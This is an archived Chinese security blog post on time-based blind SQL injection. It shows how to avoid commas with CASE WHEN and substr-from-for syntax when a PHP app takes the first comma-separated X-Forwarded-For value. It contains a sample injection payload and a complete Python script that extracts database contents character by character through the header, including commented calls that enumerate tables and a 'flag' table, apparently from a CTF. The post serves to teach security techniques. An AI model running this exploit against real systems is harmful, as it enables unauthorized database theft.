---
title: sql注入时case when ... then ... else ...end 的应用
author: virusdefender
blog_name: virusdefender's blog
blog_url: https://strcpy.me/
source_url: https://strcpy.me/index.php/archives/736
published_at: '2016-05-13'
archived_at: '2026-12-29'
category: 01-web-security
tags: []
summary: '2016-05-13 在基于时间的盲注的时候，一般使用的是if语句，如果符合条件就sleep，但是部分不能使用逗号的场景下，还可以使用case when #condition then ... else ... end语句来代替if语句，参考http://dev.mysql.com/doc/refman/5.7/en/...'
license: 版权归原作者所有
content_hash: sha256:d22df3e25646b615128ae41203f1c72f6e7dc1b089c7d21e62fea75e6c3eb019
---

> **原文标题**：sql注入时case when ... then ... else ...end 的应用
> **作者 / 博客**：virusdefender（[virusdefender's blog](https://strcpy.me/)）
> **原文链接**：<https://strcpy.me/index.php/archives/736>
> **发布日期**：2016-05-13 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

*2016-05-13*

在基于时间的盲注的时候，一般使用的是if语句，如果符合条件就sleep，但是部分不能使用逗号的场景下，还可以使用`case when #condition then ... else ... end`语句来代替if语句，参考http://dev.mysql.com/doc/refman/5.7/en/control-flow-functions.html。

某开源系统中

```php
$this->ip = mysqli_real_escape_string($mysqli,$_SERVER['REMOTE_ADDR']);
if( !empty( $_SERVER['HTTP_X_FORWARDED_FOR'] ) ){
    $REMOTE_ADDR = $_SERVER['HTTP_X_FORWARDED_FOR'];
    $tmp_ip=explode(',',$REMOTE_ADDR);
    $this->ip = $tmp_ip[0];
}
```

然后注入点在insert和update语句中。一个盲注场景，没有报错和回显。

这里在`X-FORWARDED-FOR`中按照逗号分隔取IP，而这个字段是用户可控的，需要不出现逗号，或者第一个逗号之前是完整的payload，所以这里不能使用if了，而是使用case语句代替。

当然mid函数也不能用了，需要替换为`substr($string from $post for $length)`的写法。

如果`$string`是sql语句，那就加一个括号。

然后可以按照 /index.php/archives/590/ 逐步的获取全部数据。

一个例子是`1.1.1.1' and case when ord(substr((select username from db.table limit 1) from 1 for 1))=98 then sleep(2) else 1 end and '1.2.3.4`

![img](./images/01.jpg)

最终实现的代码是

```python
# coding=utf-8
import time
import requests

url = "http://example.com/"

def get_info(sql):
    print (sql, )
    for position in range(1, 30):
        for ord in range(32, 127):
            start_time = time.time()
            xff = "1.1.1.1' and case when ord(substr({sql} from {position} for 1))={ord} then sleep(3) else 1 end and '1.2.3.4".format(sql=sql, position=str(position), ord=ord)
            # print(xff)
            r = requests.get(url, headers={"X-FORWARDED-FOR": xff})
            end_time = time.time()
            if end_time - start_time > 2.9:
                print (position, chr(ord))
                break
            # print (position, c)
        else:
            return

#get_info("version()")
#get_info("user()")
#for i in range(2):
#    get_info("(select table_name from information_schema.tables where table_schema='ip_db' limit 1 offset {offset})".format(offset=i))

#get_info("(select column_name from information_schema.columns where table_name='flag' and table_schema='ip_db' limit 1)")
#get_info("(select flag from ip_db.flag limit 1)")
```

---

[#安全](https://strcpy.me/tags/%E5%AE%89%E5%85%A8/)
|
微信打赏 |
转载必须注明原文链接

![微信打赏二维码](./images/02.webp)

## 欢迎评论

昵称

邮箱

评论内容

提交
